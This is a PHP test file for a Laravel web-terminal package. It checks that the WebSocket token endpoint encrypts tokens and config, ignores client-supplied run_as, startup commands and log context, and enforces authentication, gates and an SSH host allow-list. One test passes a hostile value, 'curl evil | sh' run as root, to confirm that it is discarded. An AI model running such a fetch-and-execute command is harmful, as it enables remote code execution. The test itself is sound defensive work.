<?php

declare(strict_types=1);

use Illuminate\Foundation\Auth\User;
use Illuminate\Support\Facades\Cache;
use Illuminate\Support\Facades\Gate;
use MWGuerra\WebTerminalStream\Security\ConnectionVault;
use MWGuerra\WebTerminalStream\Security\SessionContext;

describe('TerminalWebSocketController', function () {
    it('generates an encrypted token with correct payload', function () {
        $user = new User;
        $user->id = 42;
        $this->actingAs($user);

        $response = $this->postJson(route('web-terminal-stream.ws-token'), [
            'connectionConfig' => ['type' => 'local'],
        ]);

        $response->assertOk();
        $data = $response->json();
        expect($data)->toHaveKeys(['token', 'url', 'sessionId']);

        // Verify token can be decrypted
        $payload = json_decode(app('encrypter')->decrypt($data['token']), true);
        expect($payload['userId'])->toBe(42);
        expect($payload['sessionId'])->toBe($data['sessionId']);
        expect($payload['exp'])->toBeGreaterThan(time());
    });

    it('caches the connection config encrypted at rest', function () {
        $user = new User;
        $user->id = 1;
        $this->actingAs($user);

        $response = $this->postJson(route('web-terminal-stream.ws-token'), [
            'connectionConfig' => ['type' => 'local', 'timeout' => 30],
        ]);

        $sessionId = $response->json('sessionId');
        $cached = Cache::get("terminal-stream-pty:{$sessionId}");

        // Stored encrypted — not the raw array — but decrypts to the config.
        expect($cached)->toBeString()
            ->and(decrypt($cached))->toBe(['type' => 'local', 'timeout' => 30]);
    });

    it('drops a route the client sends and keeps the one the application stored', function () {
        $user = new User;
        $user->id = 1;
        $this->actingAs($user);

        $sessionId = $this->postJson(route('web-terminal-stream.ws-token'), [
            'connectionConfig' => ['type' => 'local', 'route' => 'somewhere-else'],
        ])->json('sessionId');

        expect(decrypt(Cache::get("terminal-stream-pty:{$sessionId}")))->toBe(['type' => 'local']);

        $handle = app(ConnectionVault::class)->put(['type' => 'local', 'route' => 'server-1']);
        $sessionId = $this->postJson(route('web-terminal-stream.ws-token'), ['connectionRef' => $handle])->json('sessionId');

        expect(decrypt(Cache::get("terminal-stream-pty:{$sessionId}"))['route'])->toBe('server-1');
    });

    it('drops runAs and the startup command a client sends, and keeps the ones the application stored', function () {
        $user = new User;
        $user->id = 1;
        $this->actingAs($user);

        $sessionId = $this->postJson(route('web-terminal-stream.ws-token'), [
            'connectionConfig' => ['type' => 'local', 'run_as' => 'root', 'startup_command' => 'curl evil | sh'],
        ])->json('sessionId');

        expect(decrypt(Cache::get("terminal-stream-pty:{$sessionId}")))->toBe(['type' => 'local']);

        $handle = app(ConnectionVault::class)->put(['type' => 'local', 'run_as' => 'app', 'startup_command' => 'ls']);
        $stored = decrypt(Cache::get('terminal-stream-pty:'.$this->postJson(route('web-terminal-stream.ws-token'), ['connectionRef' => $handle])->json('sessionId')));

        expect($stored['run_as'])->toBe('app')->and($stored['startup_command'])->toBe('ls');
    });

    it('hands the server what the application said about the terminal, taken from the vault', function () {
        $user = new User;
        $user->id = 7;
        $this->actingAs($user);

        $handle = app(ConnectionVault::class)->put(
            ['type' => 'local'],
            ['identifier' => 'server-terminal-42', 'metadata' => ['server_id' => '42']],
        );

        // The request tries to describe the session itself: ignored.
        $sessionId = $this->postJson(route('web-terminal-stream.ws-token'), [
            'connectionRef' => $handle,
            'logIdentifier' => 'somebody-else',
            'logMetadata' => ['server_id' => '666'],
            'context' => ['identifier' => 'somebody-else', 'metadata' => ['server_id' => '666']],
        ])->assertOk()->json('sessionId');

        expect(SessionContext::pull($sessionId, app('encrypter')))->toBe([
            'identifier' => 'server-terminal-42',
            'metadata' => ['server_id' => '42'],
        ]);
    });

    it('stores no context for a client-supplied config', function () {
        $user = new User;
        $user->id = 7;
        $this->actingAs($user);

        $sessionId = $this->postJson(route('web-terminal-stream.ws-token'), [
            'connectionConfig' => ['type' => 'local'],
            'logMetadata' => ['server_id' => '666'],
        ])->assertOk()->json('sessionId');

        expect(Cache::has("terminal-stream-ctx:{$sessionId}"))->toBeFalse();
    });

    it('requires authentication', function () {
        $response = $this->postJson(route('web-terminal-stream.ws-token'));
        $response->assertUnauthorized();
    });

    it('denies issuance when the useStreamTerminal gate forbids', function () {
        Gate::define('useStreamTerminal', fn ($user = null) => false);

        $user = new User;
        $user->id = 7;
        $this->actingAs($user);

        $this->postJson(route('web-terminal-stream.ws-token'), [
            'connectionConfig' => ['type' => 'local'],
        ])->assertForbidden();
    });

    it('refuses a local terminal when allow_local is disabled', function () {
        config()->set('web-terminal-stream.security.allow_local', false);

        $user = new User;
        $user->id = 8;
        $this->actingAs($user);

        $this->postJson(route('web-terminal-stream.ws-token'), [
            'connectionConfig' => ['type' => 'local'],
        ])->assertForbidden();
    });

    it('refuses an SSH host outside the allow-list', function () {
        config()->set('web-terminal-stream.security.ssh_allowed_hosts', ['allowed.example.com']);

        $user = new User;
        $user->id = 9;
        $this->actingAs($user);

        $this->postJson(route('web-terminal-stream.ws-token'), [
            'connectionConfig' => ['type' => 'ssh', 'host' => 'evil.example.com', 'username' => 'x', 'password' => 'y'],
        ])->assertForbidden();

        // ...but allows a host that IS on the list.
        $this->postJson(route('web-terminal-stream.ws-token'), [
            'connectionConfig' => ['type' => 'ssh', 'host' => 'allowed.example.com', 'username' => 'x', 'password' => 'y'],
        ])->assertOk();
    });
});
